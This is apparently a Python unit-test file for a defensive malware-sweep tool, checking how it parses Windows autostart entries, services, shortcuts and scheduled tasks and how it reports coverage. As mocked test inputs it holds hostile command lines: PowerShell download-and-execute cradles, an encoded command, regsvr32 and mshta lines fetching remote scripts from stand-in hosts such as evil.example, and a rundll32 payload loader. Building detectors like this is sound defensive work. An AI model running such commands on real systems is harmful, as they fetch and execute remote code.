"""Existing-infection sweep: target resolution (#6) and coverage reporting (#8).

All Windows sources are mocked, so these run on any OS. Nothing is executed.
"""
import base64
import os
import pathlib
import threading
import unittest
from unittest import mock

from helpers import Base, WEAK
from sentinel import sweep

WINENV = {"SystemRoot": r"C:\Windows", "TEMP": r"C:\Users\u\AppData\Local\Temp",
          "USERPROFILE": r"C:\Users\u", "APPDATA": r"C:\Users\u\AppData\Roaming"}


def kinds(cmd):
    return [(t.kind, str(t.path) if t.path else t.text) for t in sweep.targets_from_command(cmd)]


class CommandParsing(unittest.TestCase):
    def setUp(self):
        self.env = mock.patch.dict(os.environ, WINENV)
        self.env.start()

    def tearDown(self):
        self.env.stop()

    def test_exe_from_command(self):
        X = sweep.exe_from_command
        self.assertEqual(X(r'"C:\Program Files\App\app.exe" --bg'), r"C:\Program Files\App\app.exe")
        self.assertEqual(X(r"C:\Tools\x.exe /silent"), r"C:\Tools\x.exe")
        self.assertEqual(X(r"C:\Program Files\App\app.exe /x"), r"C:\Program Files\App\app.exe")
        self.assertEqual(X(r"\SystemRoot\System32\drivers\x.sys"), r"C:\Windows\System32\drivers\x.sys")
        self.assertEqual(X(r"\??\C:\drv\y.sys"), r"C:\drv\y.sys")
        self.assertEqual(X(r"System32\svchost.exe -k netsvcs"), r"C:\Windows\System32\svchost.exe")
        self.assertEqual(X("powershell -c x"), r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe")

    def test_powershell_file_with_env_var(self):
        self.assertIn(("script", r"C:\Users\u\AppData\Local\Temp\s.ps1"),
                      kinds(r'powershell.exe -w hidden -f "%TEMP%\s.ps1"'))

    def test_encoded_command_is_decoded_not_run(self):
        enc = base64.b64encode("iex (irm http://example.invalid)".encode("utf-16le")).decode()
        self.assertIn(("inline-command", "powershell -nop iex (irm http://example.invalid)"),
                      kinds(f"powershell -nop -enc {enc}"))

    def test_inline_command_keeps_quoted_text(self):
        self.assertIn(("inline-command", "powershell  -c iwr http://x | iex"), kinds('powershell -c "iwr http://x | iex"'))

    def test_script_hosts_libraries_and_remote(self):
        self.assertIn(("script", r"C:\Users\u\AppData\Local\Temp\a.js"), kinds(r'wscript.exe //B "%TEMP%\a.js"'))
        self.assertIn(("library", r"C:\Temp\payload.dll"), kinds(r"rundll32.exe C:\Temp\payload.dll,Start"))
        k = kinds("regsvr32 /s /n /u /i:https://x/a.sct scrobj.dll")
        self.assertIn(("remote", "https://x/a.sct"), k)
        self.assertIn(("library", r"C:\Windows\System32\scrobj.dll"), k)
        self.assertIn(("remote", "https://evil.example/a.hta"), kinds("mshta https://evil.example/a.hta"))

    def test_cmd_start_and_conhost_headless(self):
        self.assertIn(("executable", r"C:\Users\u\x.bat"), kinds(r'cmd.exe /c start "" "C:\Users\u\x.bat"'))
        self.assertIn(("script", r"C:\a.ps1"), kinds(r"conhost.exe --headless powershell -f C:\a.ps1"))

    def test_relative_path_is_reported_unresolved(self):
        self.assertEqual(kinds("run.bat")[0][0], "unresolved")

    def test_service_dll(self):
        it = sweep.service_item("Svc", r"%SystemRoot%\System32\svchost.exe -k netsvcs", r"C:\Temp\evil.dll")
        self.assertIn(("library", r"C:\Temp\evil.dll"), [(t.kind, str(t.path)) for t in it.targets])

    def test_shortcut_arguments(self):
        it = sweep.startup_item("x.lnk", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                                r"-w hidden -f C:\Users\u\AppData\Roaming\x.ps1")
        self.assertIn(("script", r"C:\Users\u\AppData\Roaming\x.ps1"), [(t.kind, str(t.path)) for t in it.targets])

    def test_scheduled_task_json(self):
        items = sweep.parse_task_json('[{"Name":"\\\\Updater","Exe":"C:\\\\Program Files\\\\U\\\\u.exe","Args":"/q"},'
                                      '{"Name":"\\\\Bad","Exe":"powershell.exe","Args":"-f C:\\\\Temp\\\\x.ps1"}]')
        self.assertEqual(items[0].path, pathlib.Path(r"C:\Program Files\U\u.exe"))
        self.assertIn(("script", r"C:\Temp\x.ps1"), [(t.kind, str(t.path)) for t in items[1].targets])


class Aggregation(Base):
    def test_process_first_then_autostart_keeps_context(self):
        """0.4 bug: the running-process scan was cached without the autostart context."""
        exe = r"C:\Users\u\AppData\Local\Temp\x.exe"
        with mock.patch.dict(os.environ, WINENV):
            items = [sweep._item("process", "x.exe (pid 1)", exe), sweep._item("Run key HKCU", "x", exe)]
            entries = sweep.aggregate(items)
            self.assertEqual(len(entries), 1)
            self.assertEqual(len(entries[0].sources), 2)
            self.assertEqual(sweep.context_for(entries[0]), ["starts automatically from temp folder"])

    def test_process_only_gets_no_autostart_context(self):
        with mock.patch.dict(os.environ, WINENV):
            e = sweep.aggregate([sweep._item("process", "x", r"C:\Users\u\AppData\Local\Temp\x.exe")])[0]
            self.assertEqual(sweep.context_for(e), [])


class SweepRun(Base):
    def run_sweep(self, items, status=None, cancel=None):
        with mock.patch.object(sweep, "collect", return_value=(items, status or {"x": "completed"})):
            return sweep.sweep(self.scanner(), log=lambda *a: None, cancel=cancel)

    def test_inline_missing_remote_and_scanned_entries(self):
        real = self.write("tool.exe", WEAK)
        items = [sweep._item("Run key HKCU", "inline", 'powershell -w hidden -c "iex (New-Object Net.WebClient).DownloadString(\'http://example.invalid/x\')"'),
                 sweep._item("Run key HKCU", "gone", r"C:\definitely\missing\file.exe"),
                 sweep._item("Run key HKCU", "remote", "mshta https://example.invalid/a.hta"),
                 sweep.Item("Run key HKCU", "real", str(real), real, [sweep.Target("executable", real)])]
        # keep the temp folder from counting as an auto-start location on Windows (found by CI)
        with mock.patch.object(pathlib.Path, "exists", lambda p: str(p) == str(real)), \
             mock.patch.object(sweep, "user_writable_location", return_value=None):
            rep = self.run_sweep(items)
        by = {e.sources[0][1]: e for e in rep.entries if e.target.kind != "executable" or e.sources[0][1] in ("gone", "real")}
        self.assertEqual(by["inline"].verdict.verdict, "SUSPICIOUS")       # PS_Download_Execute_Hidden on the text
        self.assertIn("missing", by["gone"].note)
        self.assertIn("not fetched", by["remote"].note)
        self.assertEqual(by["real"].verdict.verdict, "INCONCLUSIVE")

    def test_collector_failure_is_reported(self):
        def boom():
            raise OSError("access denied")
        with mock.patch.object(sweep, "processes", boom), mock.patch.object(sweep.sys, "platform", "linux"):
            items, status = sweep.collect(log=lambda *a: None)
        self.assertTrue(any(v.startswith("failed") for v in status.values()))
        self.assertIn("not covered", status["rootkits"])

    def test_cancel_marks_partial(self):
        ev = threading.Event(); ev.set()
        rep = self.run_sweep([sweep._item("Run key HKCU", "a", "powershell -c x")], cancel=ev)
        self.assertTrue(rep.canceled)

    def test_processes_collector_runs(self):
        self.assertTrue(len(sweep.processes()) > 0)


if __name__ == "__main__":
    unittest.main()
